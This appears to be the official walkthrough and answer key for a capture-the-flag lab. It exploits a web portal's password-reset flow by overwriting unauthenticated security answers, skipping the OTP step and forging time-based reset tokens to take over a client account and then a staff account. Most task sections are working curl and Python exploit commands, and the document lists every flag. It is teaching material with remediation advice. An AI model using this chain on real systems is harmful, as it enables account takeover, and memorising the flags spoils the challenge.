# Clockwork: Official Walkthrough

> Spoilers. This is the author solution for every task and flag. Target in
> examples: `http://portal.zawadi.thm:8000` (map the machine IP to
> `portal.zawadi.thm` in `/etc/hosts`). Handout victim UUID:
> `7c3e9a52-5f1d-4b6a-9c2e-1a2b3c4d5e6f`.

## TL;DR

The password-reset flow has five steps (forgot → username → OTP → security
questions → reset link), but each control fails independently:

- **A.** Security-question answers are readable *and writable* with no auth →
  overwrite them so the challenge becomes one you set.
- **B.** The flow keeps no server-side state → call the security-question
  *verify* endpoint directly and it mints a reset token, OTP never checked.
- **C.** The token is `sha1(md5(time()))` and the mint second leaks in the
  `Date` header → reconstruct it, confirm against a boolean oracle, reset the
  password.

Then repeat the whole chain against the staff account whose UUID the victim's
profile leaks.

---

## Task 1: Deploy & map the recovery flow

Add the host and browse the portal through a proxy (Burp/Caido).

```bash
echo "<MACHINE_IP> portal.zawadi.thm" | sudo tee -a /etc/hosts
curl -s http://portal.zawadi.thm:8000/ | jq
```

Inspect the headers, the app ships a custom one:

```bash
curl -sD - -o /dev/null http://portal.zawadi.thm:8000/ | grep -i x-portal-build
# X-Portal-Build: zawadi-portal
```

Walking "Forgot password" in the browser reveals the five ordered steps and the
endpoint names. The key observation for later: **nothing ties the steps
together server-side.**

- Q `X-Portal-Build` value → **`zawadi-portal`**
- Q steps in the reset flow → **`5`**
- Q control that proves phone ownership → **`OTP`**

---

## Task 2: The questions nobody protects  (Flaw A)

Read the victim's security questions **with no session**:

```bash
U=7c3e9a52-5f1d-4b6a-9c2e-1a2b3c4d5e6f
curl -s http://portal.zawadi.thm:8000/api/user/$U/security-questions | jq
```

```json
[
  {"answer_row_id":620564,"user_id":41,"question_id":7, "question_text":"What was the name of your first school?"},
  {"answer_row_id":620569,"user_id":41,"question_id":16,"question_text":"What was your childhood pet's name?"},
  {"answer_row_id":620574,"user_id":41,"question_id":22,"question_text":"In which city were you born?"}
]
```

Note the internal `user_id` (41) and the answer-row ids leaking to an anonymous
caller. We don't know the real answers, so we **overwrite** them:

```bash
curl -s -X POST http://portal.zawadi.thm:8000/api/user/$U/security-questions \
  -H 'Content-Type: application/json' \
  --data '[{"question_id":7,"question_answer":"12"},
           {"question_id":16,"question_answer":"12"},
           {"question_id":22,"question_answer":"12"}]'
# {"status":"success","token":"THM{9fe6szwu27prqmla}"}
```

- Q read method → **`GET`**
- Q leaked integer field → **`user_id`**
- Q overwrite status → **`success`**
- **Flag A → `THM{9fe6szwu27prqmla}`**

---

## Task 3: Skipping the line  (Flaw B)

Call the security-question *verify* endpoint directly, no "forgot password", no
username step, **no OTP**, using the answers we just set. Capture the headers:

```bash
curl -s -D - -X POST \
  http://portal.zawadi.thm:8000/api/account/verify-security-question-answers/forgot_password \
  -H 'Content-Type: application/json' \
  --data '{"uuid":"'$U'","answers":[{"question_id":7,"answer":"12"},
          {"question_id":16,"answer":"12"},{"question_id":22,"answer":"12"}]}'
```

```
HTTP/1.1 200 OK
Date: Tue, 08 Dec 2026 06:47:15 GMT        <-- the mint second, leaked
...
{"message":"If the answers are correct a reset link was sent.","flag":"THM{8ra2aja1p1dyox3u}","status":200}
```

The server verified the answers (which we control), minted a reset token, and
"emailed" a link to the owner, **without ever checking that an OTP was issued.**
The `Date` header is the exact second the token was generated.

- Q endpoint last segment → **`forgot_password`**
- Q "rejected for missing OTP?" → **`False`**
- Q header that discloses the mint second → **`Date`**
- **Flag B → `THM{8ra2aja1p1dyox3u}`**

---

## Task 4: A token made of time  (Flaw C)

The reset token is **not random**:

```
token = sha1( md5( str(time()) ) )
```

Two details matter:
1. `md5()` is consumed as its **32-char hex string**, not the raw 16 bytes.
2. The token is generated just before the response is written, so the true
   second is the `Date` value **or 1–2 seconds earlier**.

Convert the `Date` header to an epoch second, compute candidate tokens around
it, and confirm each against the read-only oracle (`has_questions:true` only for
the valid token):

```bash
D='Tue, 08 Dec 2026 06:47:15 GMT'
MINT=$(date -u -d "$D" +%s)

tok(){ python3 -c 'import sys,hashlib;t=sys.argv[1];print(hashlib.sha1(hashlib.md5(t.encode()).hexdigest().encode()).hexdigest())' "$1"; }

for d in 0 -1 -2 1; do
  C=$(tok $((MINT+d)))
  echo -n "delta=$d $C  -> "
  curl -s http://portal.zawadi.thm:8000/api/account/$U/reset/$C
  echo
done
# delta=0 ...  -> {"has_questions":true,"status":200}   <-- HIT
```

Set a new password with the confirmed token alone, no session, no OTP, no
answers:

```bash
TOKEN=$(tok $MINT)          # whichever delta hit
NEWPW='Pwn3d-$(date +%s)!'
curl -s -X POST http://portal.zawadi.thm:8000/api/account/$U/reset/$TOKEN \
  -H 'Content-Type: application/json' --data "{\"password\":\"$NEWPW\"}"
# {"status":200}
```

Log in and read the profile:

```bash
curl -s -c jar http://portal.zawadi.thm:8000/login -o /dev/null
XSRF=$(awk '/XSRF-TOKEN/{print $7}' jar)
curl -s -b jar -c jar -X POST http://portal.zawadi.thm:8000/auth/verify \
  -H "X-XSRF-TOKEN: $XSRF" -H 'Content-Type: application/json' \
  --data "{\"uuid\":\"$U\",\"password\":\"$NEWPW\"}"
# {"needs_two_factor":false,"status":200}
curl -s -b jar http://portal.zawadi.thm:8000/api/user | jq
```

```json
{
  "uuid":"7c3e9a52-5f1d-4b6a-9c2e-1a2b3c4d5e6f",
  "email":"amina.w@example.thm",
  "role":"client",
  "flag":"THM{dakypx9vyowri3ka}",
  "relationship_manager":{"uuid":"e4862db2-4dbe-4454-85bc-100965700a1f"}
}
```

- Q token construction → **`sha1(md5(time()))`**
- Q inner digest representation → **`hex string`**
- Q oracle path word → **`reset`**
- **User flag → `THM{dakypx9vyowri3ka}`**

---

## Task 5: Pivot to staff

The profile leaked the relationship manager's UUID:
`e4862db2-4dbe-4454-85bc-100965700a1f`. It's an internal **staff** account that
uses the same recovery flow. Repeat Tasks 2–4 against it, no new technique.

The whole thing end-to-end is automated in `solution/solve.py`, which also does
this pivot:

```bash
python3 solution/solve.py http://portal.zawadi.thm:8000 7c3e9a52-5f1d-4b6a-9c2e-1a2b3c4d5e6f
```

With the staff session, hit the admin endpoints:

```bash
# (staff cookie jar from the repeated chain)
curl -s -b staffjar http://portal.zawadi.thm:8000/api/admin/clients | jq   # every client
curl -s -b staffjar http://portal.zawadi.thm:8000/api/admin/flag   | jq
# {"flag":"THM{o8qtyxritnu65jda}","status":200}
```

- Q field leaking the staff UUID → **`relationship_manager`**
- Q admin clients endpoint → **`/api/admin/clients`**
- **Root flag → `THM{o8qtyxritnu65jda}`**

---

## Task 6: Why composition is the finding

Each bug is only a **medium** on its own. It's **critical** because the fixes
don't compose:

- Random token (fix C) → an anonymous route still mints links for any UUID (B).
- Authenticate the mint route (fix B) → answers are still writable by a
  stranger (A), so the next session walks in.
- Lock down the answers (fix A) → the token is still guessable from the clock
  (C).

The chain closes only with **all three**: real identity checks on the answers, a
**stateful, OTP-gated** flow, and a **random, hashed, user-bound** token.

- Q one-word principle → **`composition`**
- Q "random token alone closes it?" → **`False`**

---

## Full flag list

| Task | Flag |
|------|------|
| 2, Broken access control | `THM{9fe6szwu27prqmla}` |
| 3, Stateless flow / OTP skip | `THM{8ra2aja1p1dyox3u}` |
| 4, Predictable token (user) | `THM{dakypx9vyowri3ka}` |
| 5, Staff pivot (root) | `THM{o8qtyxritnu65jda}` |

## Remediation (for the defender reading this)

1. Make identity checks real: security answers writable only by the
   authenticated owner, readable only after identity is proven.
2. Make the flow stateful: bind a short-lived flow id to the user + browser,
   and refuse the verify/mint/reset steps unless the OTP step is recorded as
   completed for that flow.
3. Generate the token with a CSPRNG (`secrets.token_hex(32)`), store only its
   hash, compare in constant time, bind it to the user id, expire it quickly.
4. Remove the oracle: `GET .../reset/{token}` must not answer differently for a
   valid vs invalid token.
5. Stop serialising internal ids (`user_id`, answer-row ids) on recovery routes.
